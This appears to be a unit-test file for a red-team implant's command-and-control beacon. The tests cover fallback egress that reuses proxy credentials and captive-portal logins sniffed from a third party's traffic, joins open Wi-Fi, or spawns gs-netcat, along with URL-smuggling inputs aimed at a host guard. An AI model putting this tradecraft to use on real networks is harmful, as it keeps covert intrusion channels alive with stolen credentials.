#!/usr/bin/env python3
"""The rungs, in cost order: borrow, then the implant's own radio.

Rung 1 is evidence only -- it has no verb and no risk-table row -- so the
verbs start at rung 2.

**Rung 2, borrow.** The host's proxy answered with a credential the tap
saw, and a captive portal answered the way the host answered it.
Reversible; it leaves lines in logs a human *could* read.

**Rung 3, its own radio.** An open SSID, which leaves the tapped port
altogether. Bounded three ways, and each bound is a test below: the
onboard radio only, because a USB adapter is refused on the power budget;
a **deadline per command** -- and not a time box on the association,
which nothing here ends; and a **scoped** route for this implant's own
traffic. It must never take the global default route -- an implant that
stranded itself off the path it still has is the predecessor design's
hardest anti-goal -- and a failure rolls back every command it ran.

**None of them tests its own result**, and each says so. A verb that
posted a probe of its own would be a second request out of a host where
nothing is getting out, at a moment when the reason is not yet known, and
the next check-in is that probe anyway.

**No secret is ever printed.** The borrow file is 0600 and holds the
passwords; the verb's answer names the account and the proxy.
"""

import base64
import errno
import io
import socket
import json
import os
import shutil
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock
from urllib import error as urllib_error

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(REPO_ROOT))

from software.c2 import beacon as beacon_mod
from software.c2.beacon import (
    _WAY_OUT_RADIO_ROUTE_TRIES)
from software.c2.beacon import read_way_out_policy
from software.scout import handoff
from software.tests import test_egress_decider as _decider
from software.tests import way_out_scratch as _scratch

A_CREDENTIAL = {"kind": "proxy-basic", "user": "corp\\alice",
                "secret": "s3cret", "where": "10.0.0.1:3128"}
A_PORTAL = {"url": "http://portal.lan/login", "body": "user=guest&accept=1",
            "content_type": "application/x-www-form-urlencoded"}


class RungCase(_decider.DeciderCase):
    """A beacon with a state directory, a scout document and a borrow file."""

    def setUp(self):
        super().setUp()
        self.state = _scratch.scratch(self, "raccoon-rung-")

    def beacon(self, hours_dark=24.0, tap=None, borrow=None, **extra):
        block = {"enabled": True, "state_dir": self.state}
        beacon = _scratch.assert_live(
            self, self.a_beacon(way_out=read_way_out_policy(block), **extra))
        beacon._stuck_cycles = int(hours_dark * 12)
        if tap is not None:
            handoff.write_document(self.state, {
                "version": handoff.DOCUMENT_VERSION,
                "published": __import__("time").time(),
                "evidence": beacon._egress_state(),
                "tap": tap, "identity_pre_spent": False,
                "recommendation": None})
        if borrow is not None:
            handoff.write_borrow(self.state, borrow)
        return beacon

    def beacon_with_raw_borrow(self, text, **extra):
        """A beacon whose borrow file is whatever `text` says."""
        beacon = self.beacon(**extra)
        Path(handoff.borrow_path(self.state)).write_text(text)
        return beacon


# ── rung 2: borrow ──


class TestTheCredentialVerb(RungCase):
    """Answering a 407 with a credential the host handed over in the clear."""

    def test_with_no_borrow_file_it_declines_and_says_so(self):
        answer = self.beacon()._exec_egress("credential")
        self.assertIn("[error]", answer)
        self.assertIn("scout", answer)

    def test_with_no_usable_credential_it_declines(self):
        # An NTLM header is a challenge-response, so there is no password
        # in it to borrow. Declined with that reason rather than selected
        # and silently useless.
        answer = self.beacon(borrow={"credentials": [
            {"kind": "proxy-ntlm", "user": "", "secret": "",
             "where": "10.0.0.1:3128"}]})._exec_egress("credential")
        self.assertIn("[error]", answer)
        self.assertIn("NTLM", answer)

    def test_an_account_with_no_secret_is_not_usable_either(self):
        # A Negotiate header names the account and carries no password, so
        # the user alone is not enough: selecting it would aim this
        # implant at a proxy with an empty password and spend the attempt.
        beacon = self.beacon(borrow={"credentials": [
            {"kind": "proxy-negotiate", "user": "corp\\alice", "secret": "",
             "where": "10.0.0.1:3128"}]})
        answer = beacon._exec_egress("credential")
        self.assertIn("[error]", answer)
        self.assertIsNone(beacon._proxy_session)

    def test_an_entry_with_no_kind_is_not_usable_either(self):
        # Because the verb *reads* `kind`, in the sentence it answers with
        # once the proxy and the `Proxy-Authorization` header are already
        # installed. It was not required, so such an entry was borrowed in
        # full and then the verb raised `KeyError` -- which the decider
        # reports as an attempt that failed, while this implant is in fact
        # posting through a stranger's proxy under a stranger's password.
        # The owner of "usable" owns the whole shape the verb consumes.
        beacon = self.beacon(borrow={"credentials": [
            {"user": "corp\\alice", "secret": "s3cret",
             "where": "10.0.0.1:3128"}]})
        answer = beacon._exec_egress("credential")

        self.assertIn("[error]", answer)
        self.assertIsNone(beacon._proxy_session,
                          "the credential was borrowed and then the verb "
                          "failed on its own answer")
        # And both sentences say what is actually missing. They named the
        # password for every one of the owner's four fields, which is
        # false about this entry -- it has one -- and sends whoever reads
        # the log to the scout's capture instead of to the document.
        self.assertIn("a kind", answer)
        self.assertIn("all four", answer)
        decline = beacon._egress_nothing_to_work_on("credential")
        self.assertIn("a kind", decline,
                      "the decline and the verb disagree about what is "
                      "usable")

    def test_it_makes_the_credential_the_proxy_this_implant_posts_through(self):
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        answer = beacon._exec_egress("credential")

        self.assertNotIn("[error]", answer)
        proxies = beacon._proxy_session.proxies
        self.assertEqual(proxies["https"], "http://10.0.0.1:3128")
        self.assertEqual(proxies["http"], proxies["https"])

    def test_the_secret_does_not_leave_the_borrow_file(self):
        # Not only the verb's answer. A review found the password in the
        # check-in payload's `proxy_active` and in `proxyinfo`'s output,
        # because it had been written into the proxy URL -- so a third
        # party's credential, captured from their traffic, was persisted
        # in the team server's database and rendered in its panel from the
        # next check-in onward. That is a finding against the operator on
        # any engagement with scoped credential handling.
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        answer = beacon._exec_egress("credential")

        # **The account is no longer in the answer either.** This
        # required it, on the reasoning that the operator needs to know
        # which account was used; the trail is where that answer lands,
        # and a user name is text a third party's traffic shaped. It is
        # in the borrow file, which the window's end removes, and the
        # `Proxy-Authorization` the session carries says which one was
        # taken.
        self.assertNotIn("corp\\alice", answer)
        self.assertIn("10.0.0.1:3128", answer)
        for where, text in (("the verb's answer", answer),
                            ("the check-in payload",
                             json.dumps(beacon._system_info())),
                            ("proxyinfo", beacon._exec_proxyinfo()),
                            ("the session's proxies",
                             json.dumps(beacon._proxy_session.proxies))):
            with self.subTest(where=where):
                self.assertNotIn("s3cret", text, where)
                self.assertNotIn("czNjcmV0", text, where)

    def test_the_credential_still_authenticates_the_proxy(self):
        # Keeping it out of the URL must not mean dropping it: the header
        # is what answers the 407.
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        beacon._exec_egress("credential")
        header = beacon._proxy_session.headers.get("Proxy-Authorization", "")
        self.assertTrue(header.startswith("Basic "))
        self.assertEqual(
            base64.b64decode(header.split(None, 1)[1]).decode(),
            "corp\\alice:s3cret")

    def test_it_does_not_claim_the_implant_can_now_get_out(self):
        answer = self.beacon(
            borrow={"credentials": [A_CREDENTIAL]})._exec_egress("credential")
        self.assertIn("Not a test", answer)

    def test_it_selects_by_index_and_by_account(self):
        """Which credential was taken, read from the session it set up.

        **Not from the answer's prose**, which is where this looked and
        which no longer names the account: `_egress_act` writes that
        answer onto the append-only trail, and a user name is text a
        third party's traffic shaped -- measured, one
        `Proxy-Authorization` header off the wire gave a
        40,185-character trail line naming the account verbatim. The
        `Proxy-Authorization` the verb installs is the stronger
        evidence anyway: it is what the next check-in actually sends.
        """
        import base64

        second = dict(A_CREDENTIAL, user="corp\\bob", secret="other")
        borrow = {"credentials": [A_CREDENTIAL, second]}
        for target, user, secret in (
                ("", "corp\\alice", A_CREDENTIAL["secret"]),
                ("1", "corp\\alice", A_CREDENTIAL["secret"]),
                ("2", "corp\\bob", "other"),
                ("corp\\bob", "corp\\bob", "other")):
            with self.subTest(target=target):
                beacon = self.beacon(borrow=borrow)
                answer = beacon._exec_egress(("credential " + target).strip())
                self.assertNotIn("[error]", answer)
                self.assertNotIn(user, answer,
                                 "the account name is on the trail")
                expected = "Basic " + base64.b64encode(
                    ("%s:%s" % (user, secret)).encode("utf-8")).decode()
                self.assertEqual(
                    beacon._proxy_session.headers["Proxy-Authorization"],
                    expected,
                    "the session was built with another credential than the "
                    "one %r names" % (target,))

    def test_an_index_outside_the_list_is_refused_with_the_count(self):
        answer = self.beacon(
            borrow={"credentials": [A_CREDENTIAL]})._exec_egress(
                "credential 7")
        self.assertIn("[error]", answer)
        self.assertIn("1", answer)

    def test_a_build_told_to_connect_directly_refuses_it(self):
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]},
                             proxy_mode="none")
        answer = beacon._exec_egress("credential")
        self.assertIn("[error]", answer)
        self.assertIn("none", answer)
        self.assertIsNone(beacon._proxy_session)

    def test_a_borrow_file_that_is_rubbish_declines_rather_than_raising(self):
        for text in ("", "{not json", "[]",
                     '{"version": 1, "credentials": "alice"}',
                     '{"version": 1, "credentials": [17]}',
                     '{"version": 1, "credentials": [{"kind": "x"}]}',
                     # A version this implant does not know: the two halves
                     # are upgraded by two different installs, and this is
                     # the file that selects a credential.
                     '{"version": 99, "credentials": [{"kind": "proxy-basic",'
                     ' "user": "a", "secret": "b", "where": "c:1"}]}'):
            with self.subTest(text=text):
                beacon = self.beacon_with_raw_borrow(text)
                self.assertIn("[error]", beacon._exec_egress("credential"))


class TestABorrowFileFromAPreviousOutage(RungCase):
    """The scout removes it when a window closes; a dead scout cannot.

    So the one way a stale borrow file survives is a scout that died in
    an earlier outage with its capture still on the disk -- and then
    there is no fresh document either, and nothing else about the
    situation to notice with. Replaying a third party's credential that
    this implant has no current evidence for is the one thing the quiet
    rung should not do on a guess.

    Judged against the **window's own stamp** and not a configured age: a
    living scout rewrites the file every publish, so "written before this
    window opened" is exact, it needs no second freshness rule beside
    `document_max_age_seconds`, and it leaves rung 2 working for the whole
    of an outage whose scout died halfway through.
    """

    def stamp(self, written):
        path = handoff.borrow_path(self.state)
        loaded = json.loads(Path(path).read_text())
        loaded["written"] = written
        Path(path).write_text(json.dumps(loaded))

    def window(self, beacon, opened):
        beacon._way_out_write(beacon_mod._WAY_OUT_STATE_NAME, {
            "version": beacon_mod._WAY_OUT_STATE_VERSION,
            "opened": opened, "touched": __import__("time").time(),
            "stuck_cycles": beacon._stuck_cycles, "spent": 0, "budget": 3,
            "evidence": beacon._egress_state()})

    def test_one_written_before_this_window_opened_is_refused(self):
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        now = __import__("time").time()
        self.window(beacon, opened=now)
        self.stamp(now - 7200)

        answer = beacon._exec_egress("credential")
        self.assertIn("[error]", answer)
        self.assertIn("previous outage", answer)
        self.assertIsNone(beacon._proxy_session)

    def test_one_written_inside_this_window_is_used(self):
        # The scout died an hour into a week-long outage: the credential
        # is this outage's, so the rung works.
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        now = __import__("time").time()
        self.window(beacon, opened=now - 86400)
        self.stamp(now - 3600)

        self.assertNotIn("[error]", beacon._exec_egress("credential"))

    def test_one_with_no_stamp_at_all_is_believed(self):
        # A scout older than the field. Reading it as stale would turn an
        # upgrade into a rung that never fires again.
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        self.window(beacon, opened=__import__("time").time())
        path = handoff.borrow_path(self.state)
        loaded = json.loads(Path(path).read_text())
        del loaded["written"]
        Path(path).write_text(json.dumps(loaded))

        self.assertNotIn("[error]", beacon._exec_egress("credential"))

    def test_with_no_window_open_the_operator_is_not_second_guessed(self):
        # `egress credential` typed by hand on a recovered implant: there
        # is no window to compare against, and refusing would be this
        # verb deciding something the operator already decided.
        beacon = self.beacon(borrow={"credentials": [A_CREDENTIAL]})
        self.stamp(__import__("time").time() - 7200)
        self.assertNotIn("[error]", beacon._exec_egress("credential"))

    def test_the_portal_arm_is_held_to_it_too(self):
        beacon = self.beacon(borrow={"portal": A_PORTAL})
        now = __import__("time").time()
        self.window(beacon, opened=now)
        self.stamp(now - 7200)

        answer = beacon._exec_egress("portal")
        self.assertIn("[error]", answer)
        self.assertIn("previous outage", answer)


class TestEveryWayOutSessionSaysWhereItGoes(RungCase):
    """No way-out verb may fall through to the environment's proxy.

    The invariant two rounds in a row were spent on, as one test rather
    than a judgement per call site. `_HttpSession` starts with
    `trust_env = True`, and `_build_opener` appends a `ProxyHandler`
    only when `proxies` is set **or** `trust_env` is off -- so a fresh
    session with neither gets `urllib`'s default handler, which is
    `getproxies()`, which is `http_proxy` from this process's
    environment.

    Round 41 closed that door on `self._proxy_session`; round 42 found
    it open on the environment, in the same verb, because each of the
    six fresh-session builders was judged on its own. This asserts the
    property of every way-out verb that posts, so a seventh builder
    fails the suite instead of waiting for a reviewer.
    """

    def sessions(self, beacon):
        """Every session a verb posts with, and what it would use."""
        used = []

        def record(inner, *_args, **_kwargs):
            used.append({"proxies": dict(getattr(inner, "proxies", None)
                                         or {}),
                         "trust_env": getattr(inner, "trust_env", None)})
            return beacon_mod._HttpResponse(200, b"")

        for name in ("post_raw", "post"):
            patcher = mock.patch.object(beacon_mod._HttpSession, name, record)
            patcher.start()
            self.addCleanup(patcher.stop)
        return used

    def test_a_verb_either_names_its_proxy_or_refuses_the_environment(self):
        # Both shapes a verb can leave a session in: `portal` **posts**
        # with one and throws it away, `credential` **installs** one for
        # every later check-in. Each is a path a request leaves by, so
        # each has to say where it goes.
        judged = []
        # **Every priced verb, from the implant's own table.** This
        # swept a hand-written pair -- 2 of 7 -- and the sixth session
        # builder (`_egress_select_proxy`, the verb `proxy`) was the one
        # it missed, which is the verb that *installs* its session for
        # every later check-in. A hand-written list is how
        # `_egress_portal` was wrong twice.
        # The argument each selecting verb needs to get as far as
        # building a session; the rest take none.
        arguments = {"proxy": "1", "credential": "1"}
        # **The build has every leg**, so a verb the *fixture* refuses
        # cannot hide a session builder inside it. The first form left
        # `gsocket`, `radio` and `identity` declined before their code
        # ran -- 7 looped, 3 asserted -- so a builder added in any of
        # those three would not have failed the suite. All three are
        # sessionless today (checked by reading: `_egress_gsocket`
        # spawns a child, `_egress_identity` writes one file, and
        # `_egress_radio` goes through `_way_out_bind`, whose four
        # branches all turn `trust_env` off), and the point is that the
        # loop reaches them.
        reached = []
        for verb in sorted(beacon_mod.EGRESS_VERBS):
            borrow = {"portal": A_PORTAL,
                      "credentials": [A_CREDENTIAL]}
            with self.subTest(verb=verb):
                beacon = self.beacon(borrow=borrow)
                beacon._proxy_session = None
                # A discovered candidate, so the `proxy` verb has
                # something to select and reaches the builder this test
                # exists for.
                beacon._proxy._discovered = [
                    {"url": "http://10.0.0.9:8080", "source": "test"}]
                used = self.sessions(beacon)
                with mock.patch.object(beacon_mod,
                                       "_way_out_on_this_network",
                                       lambda host: True):
                    answer = beacon._exec_egress(
                        ("%s %s" % (verb, arguments[verb])).strip()
                        if verb in arguments else verb)

                installed = beacon._proxy_session
                reached.append((verb, "[error]" not in answer))
                if "[error]" in answer and not used and installed is None:
                    # A verb this build cannot run at all leaves no path
                    # behind, so there is nothing here to judge. The
                    # ones that *do* build a session are the subject,
                    # and the assertion below refuses to pass on an
                    # empty sweep.
                    continue
                if installed is not None:
                    used.append(
                        {"proxies": dict(installed.proxies or {}),
                         "trust_env": installed.trust_env,
                         "where": "installed as the active session"})
                judged.append(verb)
                for session in used:
                    self.assertTrue(
                        session["proxies"] or session["trust_env"] is False,
                        "`egress %s` used a session that names no proxy and "
                        "still trusts the environment, so `http_proxy` "
                        "decides where this request goes: %r"
                        % (verb, session))
        # And the sweep looked at something: a loop that judged nothing
        # is the test-that-cannot-fail shape this file has been bitten
        # by twice.
        self.assertIn("portal", judged)
        self.assertIn("credential", judged)
        self.assertIn("proxy", judged,
                      "the verb that *installs* a session for every later "
                      "check-in was not judged: %r" % (judged,))
        # And every verb in the implant's own table was offered to the
        # loop, so a **new** verb cannot be added without appearing
        # here.
        self.assertEqual(sorted(verb for verb, _ok in reached),
                         sorted(beacon_mod.EGRESS_VERBS),
                         "the loop did not reach every verb: %r" % (reached,))
        # **And exactly these three are declined by this fixture**, not
        # "some are". `gsocket` needs a carrier the build does not have,
        # `radio` an SSID and `identity` a scout document -- so a
        # session builder added inside one of them would not fail this
        # test, and the honest answer is to name them and say why each
        # is sessionless today rather than to claim a reach this fixture
        # does not have:
        #
        #   `_egress_gsocket` spawns `gs-netcat` through `_gsocket_start`
        #       and posts nothing.
        #   `_egress_identity` writes one file.
        #   `_egress_radio` builds its session through `_way_out_bind`,
        #       whose four branches turn `trust_env` off on every fresh
        #       one and restore the stash on the unbind.
        #
        # If that list changes, this assertion fails and whoever changed
        # it has to say which of the three now builds a session.
        self.assertEqual(
            sorted(verb for verb, ok in reached if not ok),
            ["gsocket", "identity", "radio"],
            "the set of verbs this fixture cannot run has changed, so the "
            "reading above about each of them needs re-checking: %r"
            % (reached,))


class TestThePortalVerb(RungCase):
    """A captive portal answered as the host answered it."""

    def post(self, beacon, status=200):
        """Record the one request the verb makes, without making it.

        **Patched on the class, not on `beacon._proxy_session`.** This
        installed a bare session *as* the active one and patched that
        object, so it could only ever see a verb that reaches for
        `_proxy_session` -- and it therefore pinned the defect: the
        replay went through whatever proxy that session carried, with a
        third party's `Proxy-Authorization`, and the fix (a fresh
        session) made the mock unreachable and the suite red. The
        session the verb builds for itself is the one to watch, and the
        proxies it carries are recorded with the request.
        """
        asked = []

        def post_raw(inner, url, body, headers, timeout=30):
            asked.append({"url": url, "body": body, "headers": headers,
                          "timeout": timeout,
                          "proxies": dict(getattr(inner, "proxies", None)
                                          or {}),
                          "session_headers": dict(
                              getattr(inner, "headers", None) or {})})
            return beacon_mod._HttpResponse(status, b"")

        patcher = mock.patch.object(beacon_mod._HttpSession, "post_raw",
                                    post_raw)
        patcher.start()
        self.addCleanup(patcher.stop)
        return asked

    def test_with_no_recorded_answer_it_declines(self):
        answer = self.beacon()._exec_egress("portal")
        self.assertIn("[error]", answer)
        self.assertIn("portal", answer.lower())

    def test_it_replays_the_recorded_request_once(self):
        beacon = self.beacon(borrow={"portal": A_PORTAL})
        asked = self.post(beacon)
        answer = beacon._exec_egress("portal")

        self.assertEqual(len(asked), 1)
        self.assertEqual(asked[0]["url"], A_PORTAL["url"])
        self.assertEqual(asked[0]["body"], A_PORTAL["body"].encode())
        self.assertEqual(asked[0]["headers"]["Content-Type"],
                         A_PORTAL["content_type"])
        self.assertIn("200", answer)
        self.assertIn("Not a test", answer)

    def test_a_portal_that_refuses_is_reported_and_not_retried(self):
        beacon = self.beacon(borrow={"portal": A_PORTAL})
        asked = self.post(beacon, status=403)
        answer = beacon._exec_egress("portal")
        self.assertEqual(len(asked), 1)
        self.assertIn("403", answer)

    def test_a_request_that_raises_is_reported_rather_than_propagated(self):
        beacon = self.beacon(borrow={"portal": A_PORTAL})
        # On the class, because the verb builds its own session: it used
        # to reach for `_proxy_session`, which sent the replay through
        # whatever proxy that session carried.
        with mock.patch.object(beacon_mod._HttpSession, "post_raw",
                               side_effect=OSError("no route")):
            answer = beacon._exec_egress("portal")
        self.assertIn("[error]", answer)
        self.assertIn("no route", answer)

    def test_the_replay_goes_to_the_portal_and_not_through_a_proxy(self):
        # **A listener, because a mock cannot see a socket.** This verb
        # read `self._proxy_session or self._bound_session()`, so on any
        # build whose session already carries proxies -- `proxy.mode:
        # auto` once discovery found one, and every `proxy.ntlm` build
        # from boot, whose loopback relay `_way_out_bind` goes out of
        # its way to keep -- the replay went **through the proxy**, with
        # a third party's `Proxy-Authorization` on it, and the 200 it
        # reported came from the proxy. The verb then answered "Captive
        # portal answered at <url>, as the host answered it", which is
        # the trail's `outcome` verbatim.
        #
        # The host sent that form direct, on port 80, to a private
        # address: that is how the scout saw it. `model.py` states the
        # standard this follows -- "the only honest pin on 'it does not
        # leave this host' is a listener".
        import http.server
        import threading

        seen = []

        class Listener(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers.get("content-length") or 0)
                seen.append({
                    "line": self.requestline,
                    "host": self.headers.get("host"),
                    "proxy_auth": self.headers.get("proxy-authorization"),
                    "body": self.rfile.read(length).decode()})
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *a):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Listener)
        self.addCleanup(server.server_close)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.shutdown)
        where = "127.0.0.1:%d" % server.server_port

        # **Both doors into a proxy**, because closing one left the
        # other open for a whole round: the session the beacon holds,
        # and `http_proxy` in this process's environment. A fresh
        # `_HttpSession` starts with `trust_env = True`, and
        # `_build_opener` appends a `ProxyHandler` only when `proxies`
        # is set or `trust_env` is off -- so with neither, `urllib`
        # installs the default one, which is `getproxies()`. Measured on
        # Linux against two listeners: the replay arrived at the proxy.
        #
        # The portal is the listener and the proxy points at the *same*
        # listener, so a replay that went through a proxy and one that
        # went direct both arrive here and only the request line and the
        # header tell them apart. (On macOS `getproxies` bypasses
        # loopback through the system configuration, which is why this
        # asserts on the request line rather than on which listener was
        # hit: the line is what the code decides and the bypass is not.)
        for door in ("the session the beacon holds", "http_proxy"):
            with self.subTest(door=door):
                del seen[:]
                beacon = self.beacon(borrow={"portal": {
                    "url": "http://%s/login" % where,
                    "body": "user=guest&accept=1"}})
                if door == "http_proxy":
                    # **`no_proxy` cleared with it**, or this leg
                    # proves nothing wherever that variable is set:
                    # `proxy_bypass` consults it first, and a developer
                    # (or a harness) with `no_proxy=127.0.0.1` gets a
                    # vacuous pass. Measured -- the mutation that
                    # removes the fix survived this test until these
                    # two names were cleared, on a machine whose shell
                    # had them.
                    patched = mock.patch.dict(
                        os.environ, {"http_proxy": "http://%s" % where,
                                     "https_proxy": "http://%s" % where,
                                     "no_proxy": "", "NO_PROXY": ""})
                    patched.start()
                    self.addCleanup(patched.stop)
                else:
                    session = beacon_mod._HttpSession()
                    session.proxies = {"http": "http://%s" % where,
                                       "https": "http://%s" % where}
                    session.headers = {
                        "Proxy-Authorization": "Basic c3RvbGVu"}
                    beacon._proxy_session = session

                # The host guard refuses loopback, by number and by
                # name, and has its own tests two screens up; this one
                # is about which path carries the request, so the guard
                # is stood down for the length of it rather than worked
                # around with a name that would have to resolve.
                with mock.patch.object(beacon_mod,
                                       "_way_out_on_this_network",
                                       lambda host: True):
                    answer = beacon._exec_egress("portal")

                self.assertNotIn("[error]", answer)
                self.assertEqual(len(seen), 1, seen)
                self.assertEqual(
                    seen[0]["line"], "POST /login HTTP/1.1",
                    "the replay went through a proxy: an absolute-URI "
                    "request line is not what the host sent, and this "
                    "verb's answer says it replayed what the host sent")
                self.assertIsNone(
                    seen[0]["proxy_auth"],
                    "the replay carried a third party's proxy "
                    "credentials: %r" % (seen[0],))
                self.assertEqual(seen[0]["body"], "user=guest&accept=1")

    def test_a_recorded_portal_that_is_rubbish_declines(self):
        for portal in (17, {}, {"url": ""}, {"url": "ftp://x/y", "body": ""},
                       {"url": "http://p/l", "body": 17}):
            with self.subTest(portal=portal):
                beacon = self.beacon(borrow={"portal": portal})
                self.assertIn("[error]", beacon._exec_egress("portal"))

    def test_the_refusal_never_prints_the_captured_body(self):
        # **`borrow["portal"]["body"]` is a third party's password.**
        # It is the host's captive-portal login form verbatim, taken off
        # the wire -- and this refusal printed the whole record with
        # `%r`. A verb's answer is the task result: it reaches the team
        # server's database and panel, and on the decider's path
        # `_egress_act` writes it onto `way_out_trail.jsonl` as
        # `outcome`. `Scout._forget` deletes the borrow file when a
        # window closes precisely so no captured password is left on
        # the disk; this copied one into the append-only trail, which
        # nothing ever removes and which the operator page tells the
        # operator to read first.
        #
        # Both siblings already had it right: the credential refusal
        # prints kinds and a count, and the decider's portal decline is
        # a fixed sentence. This was the third.
        secret = "user=alice&password=Sup3rS3cret!"
        for portal in ({"url": "http://portal.lan/login", "body": 17,
                        "extra": secret},
                       {"url": "ftp://portal.lan/login", "body": secret},
                       {"url": "", "body": secret},
                       {"body": secret},
                       secret,
                       # **A secret in a *key*.** The first version of
                       # this sweep always put it in a value, and the
                       # field names are printed -- so a borrow document
                       # whose key is body-shaped walked straight out.
                       {"user=alice&password=Sup3rS3cret!": 1,
                        "url": "http://10.0.0.1/x"},
                       # **And in the URL's userinfo**, which is the
                       # case this branch is *reached for*:
                       # `_replayable_portal` refuses a URL that has
                       # any, so the one record whose URL carries a
                       # credential is exactly the one whose URL got
                       # printed.
                       {"url": "http://alice:Sup3rS3cret!@portal.corp/login",
                        "body": "a=1"},
                       {"url": "http://alice:Sup3rS3cret!@portal.corp"
                               "/login?token=abc123",
                        "body": "a=1"}):
            with self.subTest(portal=portal):
                beacon = self.beacon(borrow={"portal": portal})
                said = beacon._exec_egress("portal")
                self.assertIn("[error]", said)
                self.assertNotIn("Sup3rS3cret", said,
                                 "the captured body is in the answer, which "
                                 "reaches the panel and the trail: %s" % said)
                self.assertNotIn("password", said.lower(), said)
                self.assertNotIn("alice", said, said)
                # **And bounded.** The answer is a task result that
                # reaches the panel and, on the decider's path, the
                # append-only trail. Measured before the bound: a dict
                # of 10 000 keys produced 80 kB and one 50 000-character
                # key produced 50 kB.
                self.assertLess(len(said), 1000,
                                "the refusal is %d characters long"
                                % len(said))

    def test_the_refusal_is_bounded_in_count_and_in_length(self):
        # The field names come from a document a third party's traffic
        # shaped, so a key can be as long as a body and there can be
        # thousands of them.
        wide = {"url": "http://p.lan/l"}
        wide.update({"field-%05d" % index: 1 for index in range(10000)})
        long_key = {"x" * 50000: 1, "url": "http://p.lan/l"}
        for portal in (wide, long_key):
            with self.subTest(keys=len(portal)):
                beacon = self.beacon(borrow={"portal": portal})
                said = beacon._exec_egress("portal")
                self.assertIn("[error]", said)
                self.assertLess(len(said), 1000,
                                "the refusal is %d characters long"
                                % len(said))
                self.assertIn("does not know", said,
                              "the unexpected fields are not counted: %s"
                              % said[:200])
                self.assertNotIn("xxxx", said,
                                 "an untrusted key was printed: %s"
                                 % said[:200])

    def test_the_refusal_still_says_enough_to_act_on(self):
        # The other side, so the fix is not "say nothing": an operator
        # has to be able to tell a missing record from a malformed one,
        # and a malformed one from a wrong URL.
        beacon = self.beacon(borrow={"portal": None})
        self.assertIn("nothing", beacon._exec_egress("portal"))

        beacon = self.beacon(borrow={"portal": {"url": "ftp://p.lan/l",
                                                "body": "a=1"}})
        said = beacon._exec_egress("portal")
        self.assertIn("body", said, said)
        self.assertIn("url", said, said)
        self.assertIn("ftp://p.lan/l", said, said)

        # And the query goes, because a portal's redirect carries a
        # session token in one.
        beacon = self.beacon(borrow={"portal": {
            "url": "ftp://p.lan/l?token=abc123", "body": "a=1"}})
        said = beacon._exec_egress("portal")
        self.assertIn("ftp://p.lan/l", said, said)
        self.assertNotIn("abc123", said, said)

    def test_nothing_is_sent_for_a_record_it_cannot_replay(self):
        # Asserted as "no request was made" and not only as an error
        # string: a guard that let a non-http URL through would still
        # answer `[error]`, because urllib would fail on its own -- after
        # making a connection this verb never meant to make.
        for portal in ({"url": "ftp://files.lan/x", "body": "a=1"},
                       {"url": "http://p/l", "body": 17},
                       {"url": "https://portal.lan/login", "body": "a=1"}):
            with self.subTest(portal=portal):
                beacon = self.beacon(borrow={"portal": portal})
                asked = self.post(beacon)
                self.assertIn("[error]", beacon._exec_egress("portal"))
                self.assertEqual(asked, [])

    def test_nothing_is_sent_to_a_host_that_is_not_on_this_network(self):
        # The guard on **where** this verb sends a request lived in the
        # scout -- the process that does not send it -- over a file in a
        # directory this project's own threat model says a local
        # attacker may win. This file checked only the `http://` prefix,
        # so a planted borrow file bought one arbitrary POST, with an
        # arbitrary body, to any host it named. The scout's own rule is
        # copied here and the two are held together by
        # `test_way_out_handoff`.
        # A *name* is allowed, which is this design's documented
        # residual risk and not a defect: an implant that cannot resolve
        # one cannot check where it points, and refusing every name
        # would lose the rung in the enterprise case it exists for.
        for host in ("8.8.8.8", "134744072", "0x08080808", "8.8",
                     "127.0.0.1:11434", "[2001:db8::1]", "localhost",
                     "localhost:11434", "localhost.localdomain",
                     "ip6-localhost", "0.0.0.0"):
            with self.subTest(host=host):
                beacon = self.beacon(borrow={"portal": {
                    "url": "http://%s/burn" % host, "body": "a=1"}})
                asked = self.post(beacon)
                answer = beacon._exec_egress("portal")
                self.assertIn("[error]", answer)
                self.assertEqual(asked, [],
                                 "a request went to %r" % host)

    def test_the_host_this_verb_checks_is_the_host_it_would_post_to(self):
        # The guard sliced the authority off at the first `/`, and an
        # authority ends at `?` and `#` as well -- so `8.8.8.8?x=` was
        # read as "a name", allowed, and the POST went to 8.8.8.8.
        # Userinfo is the same mistake with a different separator:
        # `10.0.0.1@8.8.8.8` has a host of 8.8.8.8 and the guard read
        # 10.0.0.1. Both measured. The reader is `urlsplit`, which is
        # what urllib itself uses, so the string that is checked is the
        # string the request goes to.
        for url in ("http://8.8.8.8?x=/10.0.0.1/burn",
                    "http://8.8.8.8#/10.0.0.1/burn",
                    "http://10.0.0.1@8.8.8.8/burn",
                    "http://10.0.0.1:8080@8.8.8.8/burn",
                    "http://10.0.0.1@portal.corp.lan/burn",
                    "http://[2001:db8::1]/burn",
                    "http://[2001:db8::1/burn"):
            with self.subTest(url=url):
                beacon = self.beacon(borrow={"portal": {"url": url,
                                                        "body": "a=1"}})
                asked = self.post(beacon)
                self.assertIn("[error]", beacon._exec_egress("portal"))
                self.assertEqual(asked, [], "a request went to %r" % url)
        # And the ordinary shapes still replay: a portal's URL carries a
        # query string of its own more often than not.
        for url in ("http://10.0.0.1/login?token=abc",
                    "http://portal.corp.lan:8080/login",
                    "http://172.16.3.4/cgi-bin/login#form"):
            with self.subTest(allowed=url):
                beacon = self.beacon(borrow={"portal": {"url": url,
                                                        "body": "a=1"}})
                asked = self.post(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("portal"))
                self.assertEqual(len(asked), 1)
                self.assertEqual(asked[0]["url"], url,
                                 "the request went somewhere other than the "
                                 "URL the document recorded")
        # And the shapes that *are* this network keep working.
